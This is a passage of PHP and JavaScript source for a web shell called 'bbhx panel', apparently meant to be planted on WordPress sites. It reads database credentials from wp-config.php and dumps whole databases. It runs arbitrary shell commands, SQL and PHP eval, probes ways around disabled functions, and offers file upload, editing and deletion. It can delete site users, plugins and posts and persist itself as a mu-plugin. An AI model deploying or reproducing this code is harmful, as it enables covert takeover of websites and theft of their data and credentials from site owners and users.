        if (!@is_writable($p)) return ['ok' => false, 'error' => 'wp-config.php tidak writable: ' . $p];
        if (!@copy($bak, $p)) return ['ok' => false, 'error' => 'gagal restore dari ' . $bak];
        if (function_exists('opcache_invalidate')) @opcache_invalidate($p, true);
        @unlink($bak);
        return ['ok' => true, 'path' => $p, 'restored_from' => $bak];
    }
    function bbhx_s_dump($only, $file) {
        list($m, $err) = bbhx_s_db();
        if (!$m) return ['ok' => false, 'error' => $err];
        $db = '';
        $r0 = $m->query('SELECT DATABASE()');
        if ($r0 && ($row0 = $r0->fetch_row())) $db = (string) $row0[0];
        $tables = [];
        $res = $m->query('SHOW TABLES');
        if ($res) { while ($row = $res->fetch_row()) $tables[] = (string) $row[0]; $res->free(); }
        if ($only) $tables = array_values(array_intersect($tables, $only));
        while (ob_get_level() > 0) { @ob_end_clean(); }
        if (!headers_sent()) {
            @header('Content-Type: ' . ($file ? 'application/sql' : 'text/plain') . '; charset=utf-8');
            if ($file) @header('Content-Disposition: attachment; filename="' . preg_replace('/[^a-zA-Z0-9_.\-]/', '_', $db !== '' ? $db : 'dump') . '.sql"');
        }
        echo "-- bbhx dump " . date('c') . " db=" . $db . "\nSET NAMES utf8mb4;\nSET FOREIGN_KEY_CHECKS=0;\n";
        foreach ($tables as $t) {
            $cr = $m->query('SHOW CREATE TABLE `' . str_replace('`', '``', $t) . '`');
            if (!$cr) continue;
            $row = $cr->fetch_row();
            $cr->free();
            echo "\n-- Tabel " . $t . "\nDROP TABLE IF EXISTS `" . $t . "`;\n" . ($row[1] ?? '') . ";\n";
            $rr = $m->query('SELECT * FROM `' . str_replace('`', '``', $t) . '`', MYSQLI_USE_RESULT);
            if (!$rr) continue;
            $n = 0;
            while ($row = $rr->fetch_row()) {
                $vals = [];
                foreach ($row as $v) $vals[] = $v === null ? 'NULL' : "'" . $m->real_escape_string((string) $v) . "'";
                echo 'INSERT INTO `' . $t . '` VALUES (' . implode(',', $vals) . ");\n";
                if ((++$n % 500) === 0) { @flush(); }
            }
            $rr->free();
        }
        echo "\nSET FOREIGN_KEY_CHECKS=1;\n";
        exit;
    }
    function bbhx_s_wpconfig_path() {
        $c = [];
        if (defined('ABSPATH')) $c[] = rtrim(ABSPATH, '/\\') . '/wp-config.php';
        $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($dr !== '') $c[] = $dr . '/wp-config.php';
        $d = __DIR__;
        for ($i = 0; $i < 7 && $d; $i++) { $c[] = $d . '/wp-config.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        if (function_exists('getcwd')) {
            $d = getcwd();
            for ($i = 0; $i < 7 && $d; $i++) { $c[] = $d . '/wp-config.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        }
        foreach ($c as $p) { if (@is_file($p)) return $p; }
        return '';
    }
    function bbhx_s_info() {
        $u = @get_current_user();
        if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
            $pw = @posix_getpwuid(@posix_geteuid());
            if (is_array($pw) && !empty($pw['name'])) $u = $pw['name'];
        }
        $i = [
            'php' => PHP_VERSION, 'sapi' => PHP_SAPI, 'os' => PHP_OS, 'uname' => @php_uname(),
            'user' => $u, 'pid' => @getmypid(), 'cwd' => @getcwd(),
            'uid_gid' => function_exists('posix_geteuid') ? (@posix_geteuid() . ':' . @posix_getegid()) : '',
            'doc_root' => (string) ($_SERVER['DOCUMENT_ROOT'] ?? ''),
            'server' => (string) ($_SERVER['SERVER_SOFTWARE'] ?? ''),
            'server_addr' => (string) ($_SERVER['SERVER_ADDR'] ?? ''),
            'server_name' => (string) ($_SERVER['SERVER_NAME'] ?? ''),
            'https' => (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 1 : 0,
            'self' => BBHX_SELF, 'self_url' => bbhx_s_url(BBHX_SELF),
            'shell_version' => 4, 'key_required' => (BBHX_KEY !== '') ? 1 : 0,
            'exec_engine' => bbhx_s_engine(),
            'bypass' => [
                'pcntl_exec' => bbhx_s_pcntl_ok(),
                'ffi' => class_exists('FFI'),
                'com' => (class_exists('COM') && stripos(PHP_OS, 'WIN') === 0),
                'ld_preload' => bbhx_s_ldp_ready(),
            ],
            'disable_functions' => implode(',', bbhx_s_disabled()),
            'open_basedir' => (string) ini_get('open_basedir'),
            'memory_limit' => (string) ini_get('memory_limit'),
            'max_execution_time' => (string) ini_get('max_execution_time'),
            'upload_max_filesize' => (string) ini_get('upload_max_filesize'),
            'post_max_size' => (string) ini_get('post_max_size'),
            'free_space' => @disk_free_space(__DIR__),
            'total_space' => @disk_total_space(__DIR__),
            'ext' => [
                'mysqli' => class_exists('mysqli'),
                'pdo_mysql' => extension_loaded('pdo_mysql'),
                'curl' => function_exists('curl_init'),
                'openssl' => extension_loaded('openssl'),
                'gd' => function_exists('imagecreatetruecolor'),
                'zip' => class_exists('ZipArchive'),
                'posix' => function_exists('posix_geteuid'),
                'proc_open' => function_exists('proc_open'),
                'pcntl' => function_exists('pcntl_fork') && function_exists('pcntl_exec'),
                'ffi' => class_exists('FFI'),
                'com' => class_exists('COM'),
                'ld_preload' => bbhx_s_ldp_ready(),
                'wp_cli_phar' => (function_exists('bbhx_s_which') && bbhx_s_which('wp') !== '') || @is_file(rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\') . '/wp-cli.phar'),
            ],
        ];
        $w = ['wp_config' => '', 'db_name' => '', 'db_user' => '', 'db_pass' => '', 'db_host' => '', 'table_prefix' => '', 'wp_version' => ''];
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '') {
            $w['wp_config'] = $cfg;
            $src = (string) @file_get_contents($cfg);
            foreach (['DB_NAME', 'DB_USER', 'DB_PASSWORD', 'DB_HOST'] as $k) {
                if (preg_match('/define\s*\(\s*[\'"]' . $k . '[\'"]\s*,\s*[\'"]([^\'"]*)[\'"]\s*\)/i', $src, $m)) $w[strtolower($k)] = $m[1];
            }
            if (preg_match('/\$table_prefix\s*=\s*[\'"]([^\'"]+)[\'"]/', $src, $m)) $w['table_prefix'] = $m[1];
        }
        $vp = '';
        if (defined('ABSPATH')) $vp = rtrim(ABSPATH, '/\\') . '/wp-includes/version.php';
        if ($vp === '' || !@is_file($vp)) { if ($cfg !== '') $vp = dirname($cfg) . '/wp-includes/version.php'; }
        if ($vp !== '' && @is_file($vp)) {
            $v = (string) @file_get_contents($vp);
            if (preg_match('/\$wp_version\s*=\s*[\'"]([^\'"]+)[\'"]/', $v, $m)) $w['wp_version'] = $m[1];
        }
        return array_merge($i, $w);
    }
    function bbhx_s_url($path) {
        $dr = rtrim(str_replace('\\', '/', (string) ($_SERVER['DOCUMENT_ROOT'] ?? '')), '/');
        $p = str_replace('\\', '/', (string) $path);
        if ($dr !== '' && stripos($p, $dr) === 0) $p = substr($p, strlen($dr));
        return $p;
    }
    function bbhx_s_abs($p) {
        $p = (string) $p;
        if ($p === '') return (string) getcwd();
        if (preg_match('#^([A-Za-z]:[\\\\/]|/)#', $p)) return $p;
        return rtrim((string) getcwd(), '/\\') . DIRECTORY_SEPARATOR . $p;
    }
    function bbhx_s_db() {
        $w = bbhx_s_info();
        if ($w['db_name'] === '') return [null, 'wp-config/DB_NAME tidak ketemu'];
        if (!class_exists('mysqli')) return [null, 'mysqli tidak tersedia'];
        $host = $w['db_host']; $port = null;
        if (strpos($host, ':') !== false && strpos($host, '/') === false) { list($host, $port) = explode(':', $host, 2); }
        try {
            $m = @new mysqli($host, $w['db_user'], $w['db_pass'], $w['db_name'], $port !== null ? (int) $port : null);
        } catch (Throwable $e) {
            return [null, 'mysqli: ' . $e->getMessage()];
        }
        if (!$m || $m->connect_errno) return [null, 'mysqli connect gagal: ' . ($m ? $m->connect_error : 'n/a')];
        @$m->set_charset('utf8mb4');
        return [$m, null];
    }
    function bbhx_s_sql($q) {
        $q = trim((string) $q);
        if ($q === '') return ['ok' => false, 'error' => 'query kosong'];
        list($m, $err) = bbhx_s_db();
        if (!$m) return ['ok' => false, 'error' => $err];
        try {
            $res = $m->query($q);
            if ($res === false) return ['ok' => false, 'error' => $m->error];
            if ($res === true) return ['ok' => true, 'type' => 'exec', 'affected' => $m->affected_rows, 'insert_id' => $m->insert_id];
            $cols = [];
            foreach ($res->fetch_fields() as $f) $cols[] = $f->name;
            $rows = []; $n = 0;
            while ($row = $res->fetch_row()) { $rows[] = $row; if (++$n >= 2000) break; }
            $res->free();
            return ['ok' => true, 'type' => 'rows', 'columns' => $cols, 'rows' => $rows, 'count' => count($rows), 'truncated' => $n >= 2000];
        } catch (Throwable $e) {
            return ['ok' => false, 'error' => $e->getMessage()];
        }
    }
    function bbhx_s_ls($dir) {
        $dir = bbhx_s_abs($dir);
        if (!@is_dir($dir)) return ['ok' => false, 'error' => 'bukan folder: ' . $dir];
        $dh = @opendir($dir);
        if (!$dh) return ['ok' => false, 'error' => 'tidak bisa buka folder: ' . $dir];
        $items = [];
        while (($e = @readdir($dh)) !== false) {
            if ($e === '.' || $e === '..') continue;
            $p = rtrim($dir, '/\\') . DIRECTORY_SEPARATOR . $e;
            $st = @stat($p);
            $isDir = @is_dir($p);
            $items[] = [
                'name' => $e, 'path' => $p, 'type' => $isDir ? 'dir' : (@is_link($p) ? 'link' : 'file'),
                'size' => $st ? $st['size'] : 0, 'mtime' => $st ? $st['mtime'] : 0,
                'perm' => $st ? substr(sprintf('%o', $st['mode']), -4) : '', 'writable' => @is_writable($p),
            ];
        }
        @closedir($dh);
        usort($items, function ($a, $b) {
            if ($a['type'] === 'dir' && $b['type'] !== 'dir') return -1;
            if ($a['type'] !== 'dir' && $b['type'] === 'dir') return 1;
            return strcasecmp($a['name'], $b['name']);
        });
        $parent = dirname($dir);
        if ($parent === $dir) $parent = '';
        return ['ok' => true, 'dir' => $dir, 'parent' => $parent, 'items' => $items];
    }
    function bbhx_s_find($dir, $q, $max = 200) {
        $dir = bbhx_s_abs($dir);
        if (!@is_dir($dir)) return ['ok' => false, 'error' => 'bukan folder: ' . $dir];
        $q = (string) $q;
        if ($q === '') return ['ok' => false, 'error' => 'q kosong'];
        $hasWild = (strpos($q, '*') !== false || strpos($q, '?') !== false);
        $rx = '/^' . str_replace(['\*', '\?'], ['.*', '.'], preg_quote($q, '/')) . '$/i';
        $res = [];
        $walk = function ($d, $depth) use (&$walk, &$res, $q, $max, $hasWild, $rx) {
            if ($depth > 8 || count($res) >= $max) return;
            $items = @scandir($d);
            if (!is_array($items)) return;
            foreach ($items as $e) {
                if ($e === '.' || $e === '..') continue;
                $p = rtrim($d, '/\\') . DIRECTORY_SEPARATOR . $e;
                $match = $hasWild ? (bool) preg_match($rx, $e) : (stripos($e, $q) !== false);
                if ($match) {
                    $st = @stat($p);
                    $res[] = ['name' => $e, 'path' => $p, 'type' => @is_dir($p) ? 'dir' : 'file', 'size' => $st ? $st['size'] : 0, 'mtime' => $st ? $st['mtime'] : 0];
                    if (count($res) >= $max) return;
                }
                if (@is_dir($p) && !@is_link($p)) $walk($p, $depth + 1);
            }
        };
        $walk($dir, 0);
        return ['ok' => true, 'dir' => $dir, 'q' => $q, 'items' => $res, 'truncated' => count($res) >= $max];
    }
    function bbhx_s_rrm($p) {
        if (@is_link($p) || @is_file($p)) return @unlink($p);
        if (@is_dir($p)) {
            $items = @scandir($p);
            if (is_array($items)) foreach ($items as $e) { if ($e === '.' || $e === '..') continue; bbhx_s_rrm(rtrim($p, '/\\') . DIRECTORY_SEPARATOR . $e); }
            return @rmdir($p);
        }
        return false;
    }

    $raw = isset($_GET['bbhx']) && !is_array($_GET['bbhx']) ? (string) $_GET['bbhx'] : '';
    if ($raw === '' && isset($_POST['bbhx']) && !is_array($_POST['bbhx'])) $raw = (string) $_POST['bbhx'];
    $act = strtolower(trim($raw));

    if ($act === 'panel') {
        if (BBHX_KEY !== '' && !hash_equals((string) BBHX_KEY, bbhx_s_p('k'))) {
            if (!headers_sent()) { @http_response_code(403); @header('Content-Type: text/plain; charset=utf-8'); }
            echo '403 Forbidden';
            exit;
        }
        if (!headers_sent()) @header('Content-Type: text/html; charset=utf-8');
        echo <<<'HTML'
<!DOCTYPE html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>bbhx panel</title>
<style>
:root{--bg:#0e1116;--p:#161b22;--b:#2d333b;--t:#e6edf3;--d:#8b949e;--a:#58a6ff;--r:#f85149;--g:#3fb950}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--t);font:13px/1.45 ui-monospace,Consolas,Menlo,monospace}
header{display:flex;gap:10px;align-items:center;padding:8px 12px;background:#010409;border-bottom:1px solid var(--b);flex-wrap:wrap}
header b{color:var(--a)}
header span{color:var(--d)}
nav{display:flex;gap:4px;padding:6px 10px;background:var(--p);border-bottom:1px solid var(--b);flex-wrap:wrap}
nav button{background:transparent;border:1px solid transparent;color:var(--d);padding:5px 10px;border-radius:6px;cursor:pointer}
nav button.on{color:var(--t);border-color:var(--b);background:var(--bg)}
main{padding:10px}
section{display:none}
section.on{display:block}
input,textarea,button{font:inherit;color:var(--t);background:var(--bg);border:1px solid var(--b);border-radius:6px;padding:5px 8px}
button{cursor:pointer}
button:hover{border-color:var(--a)}
button.p{background:#1f6feb;border-color:#1f6feb}
pre{background:#010409;border:1px solid var(--b);border-radius:6px;padding:8px;overflow:auto;max-height:58vh;margin:6px 0;white-space:pre-wrap;word-break:break-word}
.row{display:flex;gap:6px;align-items:center;flex-wrap:wrap;margin:6px 0}
.grow{flex:1;min-width:120px}
table{border-collapse:collapse;width:100%}
th,td{border-bottom:1px solid var(--b);padding:4px 6px;text-align:left;vertical-align:top}
th{color:var(--d);font-weight:600;position:sticky;top:0;background:var(--p)}
.fs{max-height:50vh;overflow:auto;border:1px solid var(--b);border-radius:6px}
.dir{color:var(--a);cursor:pointer}
.f{cursor:pointer}
.sz{color:var(--d);white-space:nowrap}
a{color:var(--a)}
.err{color:var(--r)}
.ok{color:var(--g)}
.muted{color:var(--d)}
textarea{width:100%;min-height:38vh;resize:vertical}
</style></head><body>
<header><b>bbhx panel</b><span id="hdrinfo">loading...</span></header>
<nav><button data-t="term" class="on">Terminal</button><button data-t="files">Files</button><button data-t="db">Database</button><button data-t="php">PHP</button><button data-t="wp">WordPress</button><button data-t="info">Info</button></nav>
<main>
<section id="term" class="on">
<div class="row"><span class="muted">cwd</span><input id="tcwd" class="grow" placeholder="(default)"><button id="tclear">Clear</button></div>
<pre id="tout">ketik command lalu Enter...</pre>
<div class="row"><span class="ok">$</span><input id="tcmd" class="grow" autocomplete="off" placeholder="whoami"><button class="p" id="trun">Run</button></div>
</section>
<section id="files">
<div class="row"><button id="fup">Up</button><input id="fpath" class="grow" placeholder="/path/ke/folder"><button id="fgo">Go</button><button id="fmkdir">New folder</button><button id="fnew">New file</button><button id="fupbtn">Upload</button><input type="file" id="ffile" style="display:none"><button id="fref">Refresh</button></div>
<div class="fs"><table><thead><tr><th>Name</th><th>Size</th><th>Modified</th><th>Perm</th><th></th></tr></thead><tbody id="ftbody"></tbody></table></div>
<div class="row muted" id="fstat"></div>
<div id="editor" style="display:none">
<div class="row"><b id="ename"></b><span class="grow"></span><button class="p" id="esave">Save</button><button id="eclose">Close</button></div>
<textarea id="etext" spellcheck="false"></textarea>
</div>
</section>
<section id="db">
<div class="row muted" id="dbinfo"></div>
<div class="row"><input id="dbsql" class="grow" placeholder="SELECT * FROM wp_users LIMIT 5"><button class="p" id="dbrun">Run</button></div>
<pre id="dbout">-</pre>
<div class="fs" id="dbtable" style="display:none"><table><thead id="dbhead"></thead><tbody id="dbbody"></tbody></table></div>
</section>
<section id="php">
<div class="row muted">PHP eval (output ditangkap)</div>
<textarea id="pcode" spellcheck="false">echo PHP_VERSION;</textarea>
<div class="row"><button class="p" id="prun">Run</button></div>
<pre id="pout">-</pre>
</section>
<section id="wp">
<div class="row"><button id="wpu">Users</button><button id="wpp">Plugins</button><button id="wpt">Themes</button><button id="wppo">Posts</button><button id="wpc">wp-config</button></div>
<div class="row"><select id="wp_type"><option value="post">post</option><option value="page">page</option><option value="attachment">attachment</option><option value="any">any</option></select><select id="wp_status"><option value="any">any</option><option value="publish">publish</option><option value="draft">draft</option></select><input id="wp_q" class="grow" placeholder="search"><button id="wp_load">Load posts</button></div>
<pre id="wpout">-</pre>
<div class="fs" id="wptable" style="display:none"><table><thead id="wphead"></thead><tbody id="wpbody"></tbody></table></div>
<div id="wpcfgbox" style="display:none">
<div class="row"><input id="wpck" class="grow" placeholder="KONSTANTA (mis. WP_DEBUG)"><input id="wpcv" class="grow" placeholder="nilai"><button class="p" id="wpcset">Set define</button><button id="wpcrest" class="err">Restore backup</button></div>
</div>
</section>
<section id="info">
<div class="row"><button id="iref">Refresh</button><button id="ipersist">Persist ke mu-plugin</button><button id="iself" class="err">Self-destruct</button></div>
<pre id="iout">-</pre>
</section>
</main>
<script>
(function(){
var B=location.pathname;
var K='__BBHX_KEY__';
function U(q){return B+'?bbhx='+q+(K?'&k='+encodeURIComponent(K):'')}
function $(i){return document.getElementById(i)}
function qs(o){var a=[];for(var k in o){if(Object.prototype.hasOwnProperty.call(o,k))a.push(encodeURIComponent(k)+'='+encodeURIComponent(o[k]))}return a.join('&')}
function jget(u){return fetch(u).then(function(r){return r.json()})}
function esc(s){return String(s==null?'':s).replace(/[&<>"]/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]})}
function size(n){n=Number(n)||0;if(n<1024)return n+' B';if(n<1048576)return (n/1024).toFixed(1)+' KB';if(n<1073741824)return (n/1048576).toFixed(1)+' MB';return (n/1073741824).toFixed(2)+' GB'}
function dt(t){if(!t)return '';return new Date(t*1000).toLocaleString()}
function tab(t){var bs=document.querySelectorAll('nav button');for(var i=0;i<bs.length;i++){bs[i].className=bs[i].getAttribute('data-t')===t?'on':''}var ss=document.querySelectorAll('main section');for(var j=0;j<ss.length;j++){ss[j].className=ss[j].id===t?'on':''}if(t==='info')loadInfo();if(t==='wp'&&!curWp)loadWp('users')}
var nb=document.querySelectorAll('nav button');for(var i=0;i<nb.length;i++){nb[i].onclick=function(){tab(this.getAttribute('data-t'))}}
var hist=[],hp=0;
function term(cmd){if(!cmd)return;hist.push(cmd);hp=hist.length;var out=$('tout');out.textContent+='\n$ '+cmd+'\n';fetch(U('cmd'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({c:cmd,cwd:$('tcwd').value})}).then(function(r){return r.text()}).then(function(t){out.textContent+=t+(t.slice(-1)==='\n'?'':'\n');out.scrollTop=out.scrollHeight})}
$('trun').onclick=function(){var c=$('tcmd').value;$('tcmd').value='';term(c)};
$('tcmd').onkeydown=function(e){if(e.key==='Enter'){var c=this.value;this.value='';term(c)}else if(e.key==='ArrowUp'){if(hp>0){hp--;this.value=hist[hp]}e.preventDefault()}else if(e.key==='ArrowDown'){if(hp<hist.length-1){hp++;this.value=hist[hp]}else{hp=hist.length;this.value=''}e.preventDefault()}};
$('tclear').onclick=function(){$('tout').textContent=''};
var cur='';
function join(d,n){d=String(d||'');var s=d.indexOf('\\')>=0?'\\':'/';if(d.slice(-1)==='/'||d.slice(-1)==='\\')return d+n;return d+s+n}
function parentOf(d){d=String(d||'');if(d==='/'||d==='')return '';var i=Math.max(d.lastIndexOf('/'),d.lastIndexOf('\\'));if(i<=0)return d.slice(0,1);var p=d.slice(0,i);if(/^[A-Za-z]:$/.test(p))return p+'\\';return p}
function loadDir(d){var u=U('ls')+(d?'&d='+encodeURIComponent(d):'');jget(u).then(function(j){if(!j.ok){$('fstat').innerHTML='<span class="err">'+esc(j.error)+'</span>';return}cur=j.dir;$('fpath').value=j.dir;$('fstat').textContent='parent: '+(j.parent||'-');var h='';for(var i=0;i<j.items.length;i++){var it=j.items[i];h+='<tr data-p="'+esc(it.path)+'" data-t="'+it.type+'"><td class="'+(it.type==='dir'?'dir':'f')+'">'+esc(it.name)+(it.type==='dir'?'/':'')+'</td><td class="sz">'+(it.type==='dir'?'':size(it.size))+'</td><td class="sz">'+esc(dt(it.mtime))+'</td><td class="sz">'+esc(it.perm)+'</td><td class="sz"><a href="'+U('download')+'&f='+encodeURIComponent(it.path)+'">dl</a>'+(it.type==='dir'?'':' <a href="#" data-act="rm">rm</a>')+'</td></tr>'}$('ftbody').innerHTML=h})}
$('ftbody').onclick=function(e){var el=e.target;var tr=el.closest?el.closest('tr'):null;if(!tr)return;var path=tr.getAttribute('data-p');var type=tr.getAttribute('data-t');if(el.getAttribute('data-act')==='rm'){e.preventDefault();if(confirm('Hapus '+path+' ?'))fetch(U('rm')+'&f='+encodeURIComponent(path)).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur)});return}if(type==='dir')loadDir(path);else if(el.tagName!=='A')openFile(path)};
var editPath='';
function openFile(p){fetch(U('read')+'&f='+encodeURIComponent(p)).then(function(r){return r.text()}).then(function(t){editPath=p;$('ename').textContent=p;$('etext').value=t;$('editor').style.display='block';$('etext').focus()})}
$('esave').onclick=function(){if(!editPath)return;fetch(U('write')+'&f='+encodeURIComponent(editPath),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({d:btoa(unescape(encodeURIComponent($('etext').value)))})}).then(function(r){return r.json()}).then(function(j){alert(j.ok?'saved '+j.bytes+' bytes':'ERR '+j.error);if(j.ok)loadDir(cur)})};
$('eclose').onclick=function(){$('editor').style.display='none'};
$('fupbtn').onclick=function(){$('ffile').click()};
$('ffile').onchange=function(){if(!this.files.length)return;var fd=new FormData();fd.append('file',this.files[0]);fetch(U('upload')+'&d='+encodeURIComponent(cur),{method:'POST',body:fd}).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);else loadDir(cur);$('ffile').value=''})};
$('fmkdir').onclick=function(){var n=prompt('Nama folder baru:');if(!n)return;fetch(U('mkdir')+'&d='+encodeURIComponent(join(cur,n))).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur)})};
$('fnew').onclick=function(){var n=prompt('Nama file baru:');if(!n)return;var p=join(cur,n);fetch(U('write')+'&f='+encodeURIComponent(p),{method:'POST',body:''}).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur);openFile(p)})};
$('fgo').onclick=function(){loadDir($('fpath').value)};
$('fpath').onkeydown=function(e){if(e.key==='Enter')loadDir(this.value)};
$('fup').onclick=function(){var p=parentOf(cur);if(p)loadDir(p)};
$('fref').onclick=function(){loadDir(cur)};
function runDb(){var q=$('dbsql').value;if(!q)return;fetch(U('sql'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({q:q})}).then(function(r){return r.json()}).then(function(j){$('dbtable').style.display='none';if(!j.ok){$('dbout').textContent='ERROR: '+j.error;$('dbout').className='err';return}if(j.type==='exec'){$('dbout').textContent='OK: '+j.affected+' row(s) affected, insert_id='+j.insert_id;$('dbout').className='ok';return}$('dbout').textContent=j.count+' row(s)'+(j.truncated?' (dipotong 2000)':'');$('dbout').className='';var h='<tr>';for(var c=0;c<j.columns.length;c++)h+='<th>'+esc(j.columns[c])+'</th>';h+='</tr>';$('dbhead').innerHTML=h;var b='';for(var r=0;r<j.rows.length;r++){b+='<tr>';for(var k=0;k<j.rows[r].length;k++){b+='<td>'+esc(j.rows[r][k])+'</td>'}b+='</tr>'}$('dbbody').innerHTML=b;$('dbtable').style.display='block'})}
$('dbrun').onclick=runDb;$('dbsql').onkeydown=function(e){if(e.key==='Enter')runDb()};
$('prun').onclick=function(){var enc=btoa(unescape(encodeURIComponent($('pcode').value)));fetch(U('php'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({c:enc})}).then(function(r){return r.text()}).then(function(t){$('pout').textContent=t||'(kosong)'})};
function loadInfo(){jget(U('info')).then(function(j){if(!j.ok){$('iout').textContent='ERR '+j.error;return}$('iout').textContent=JSON.stringify(j.info,null,2);var i=j.info;$('hdrinfo').textContent='PHP '+i.php+' | '+i.user+' | WP '+(i.wp_version||'?')+' | DB '+(i.db_name||'?')+' | sh v'+(i.shell_version||'?')+' '+(i.exec_engine||'-');$('dbinfo').textContent='DB: '+(i.db_name||'?')+' @ '+(i.db_host||'?')+' user='+(i.db_user||'?')+' prefix='+(i.table_prefix||'?')})}
$('iref').onclick=loadInfo;
$('ipersist').onclick=function(){fetch(U('persist')).then(function(r){return r.json()}).then(function(j){alert(j.ok?'persist OK:\n'+j.path+'\nURL: '+j.url:'ERR '+j.error)})};
$('iself').onclick=function(){if(!confirm('Hapus file shell ini?'))return;fetch(U('selfdestruct')+'&confirm=1').then(function(r){return r.json()}).then(function(j){alert(j.ok?'deleted':'ERR '+j.error)})};
jget(U('info')).then(function(j){if(j&&j.ok){var i=j.info;$('tcwd').value=i.cwd||'';$('hdrinfo').textContent='PHP '+i.php+' | '+i.user+' | WP '+(i.wp_version||'?')+' | DB '+(i.db_name||'?')+' | sh v'+(i.shell_version||'?')+' '+(i.exec_engine||'-');$('dbinfo').textContent='DB: '+(i.db_name||'?')+' @ '+(i.db_host||'?')+' user='+(i.db_user||'?')+' prefix='+(i.table_prefix||'?')}}).catch(function(){});
var curWp='';
function wpMsg(t,c){var o=$('wpout');o.textContent=t;o.className=c||''}
function wpShow(cols,rows){var h='<tr>';for(var i=0;i<cols.length;i++)h+='<th>'+esc(cols[i])+'</th>';h+='</tr>';$('wphead').innerHTML=h;$('wpbody').innerHTML=rows.join('');$('wptable').style.display=rows.length?'block':'none'}
function wpFail(j){wpMsg('ERR '+(j&&j.error?j.error:'gagal'),'err')}
function loadWp(kind){
 curWp=kind;$('wpcfgbox').style.display=kind==='config'?'block':'none';
 if(kind==='users'){jget(U('wpusers')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' user(s)','ok');wpShow(['ID','LOGIN','EMAIL','ROLES',''],j.items.map(function(u){return '<tr><td>'+u.id+'</td><td>'+esc(u.login)+'</td><td>'+esc(u.email)+'</td><td>'+esc((u.roles||[]).join(','))+'</td><td><a href="#" data-wp="deluser" data-login="'+esc(u.login)+'">del</a></td></tr>'}))})}
 else if(kind==='plugins'){jget(U('wpplugins')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' plugin(s) — * = aktif','ok');wpShow(['A','NAME','VERSION','FILE',''],j.items.map(function(p){return '<tr><td>'+(p.active?'*':'')+'</td><td>'+esc(p.name)+'</td><td>'+esc(p.version)+'</td><td>'+esc(p.file)+'</td><td><a href="#" data-wp="'+(p.active?'plugoff':'plugon')+'" data-file="'+esc(p.file)+'">'+(p.active?'off':'on')+'</a> <a href="#" data-wp="plugdel" data-file="'+esc(p.file)+'">del</a></td></tr>'}))})}
 else if(kind==='themes'){jget(U('wpthemes')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' theme(s), aktif: '+j.current,'ok');wpShow(['SLUG','NAME','VERSION','AKTIF'],j.items.map(function(t){return '<tr><td>'+esc(t.slug)+'</td><td>'+esc(t.name)+'</td><td>'+esc(t.version)+'</td><td>'+(t.active?'*':'')+'</td></tr>'}))})}
 else if(kind==='posts'){jget(U('wpposts')+'&type='+encodeURIComponent($('wp_type').value)+'&status='+encodeURIComponent($('wp_status').value)+'&q='+encodeURIComponent($('wp_q').value)).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' post(s)','ok');wpShow(['ID','TITLE','TYPE','STATUS','DATE',''],j.items.map(function(p){return '<tr><td>'+p.id+'</td><td>'+esc(p.title)+'</td><td>'+esc(p.type)+'</td><td>'+esc(p.status)+'</td><td>'+esc(p.date)+'</td><td><a href="#" data-wp="postdel" data-id="'+p.id+'">del</a></td></tr>'}))})}
 else if(kind==='config'){jget(U('wpconfig')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.path+' | writable='+(j.writable?1:0)+' | backup='+(j.backup?1:0)+' | prefix='+j.table_prefix,'ok');var rows=[];for(var k in j.defines){if(Object.prototype.hasOwnProperty.call(j.defines,k))rows.push('<tr><td>'+esc(k)+'</td><td>'+esc(j.defines[k])+'</td></tr>')}wpShow(['DEFINE','VALUE'],rows)})}
}
$('wpu').onclick=function(){loadWp('users')};$('wpp').onclick=function(){loadWp('plugins')};$('wpt').onclick=function(){loadWp('themes')};$('wppo').onclick=function(){loadWp('posts')};$('wpc').onclick=function(){loadWp('config')};$('wp_load').onclick=function(){loadWp('posts')};
$('wptable').onclick=function(e){var el=e.target;if(!el.getAttribute)return;var a=el.getAttribute('data-wp');if(!a)return;e.preventDefault();
 var done=function(j){if(!j.ok)alert('ERR '+j.error);loadWp(curWp)};
 if(a==='deluser'){if(!confirm('Hapus user '+el.getAttribute('data-login')+' ?'))return;fetch(U('wpuserdel')+'&login='+encodeURIComponent(el.getAttribute('data-login'))).then(function(r){return r.json()}).then(done)}
 else if(a==='plugon'||a==='plugoff'){fetch(U('wpplugin')+'&op='+(a==='plugon'?'activate':'deactivate')+'&file='+encodeURIComponent(el.getAttribute('data-file'))).then(function(r){return r.json()}).then(done)}
 else if(a==='plugdel'){if(!confirm('Hapus plugin '+el.getAttribute('data-file')+' ?'))return;fetch(U('wpplugin')+'&op=delete&file='+encodeURIComponent(el.getAttribute('data-file'))).then(function(r){return r.json()}).then(done)}
 else if(a==='postdel'){if(!confirm('Hapus post #'+el.getAttribute('data-id')+' ?'))return;fetch(U('wppost')+'&op=delete&id='+encodeURIComponent(el.getAttribute('data-id'))).then(function(r){return r.json()}).then(done)}
};
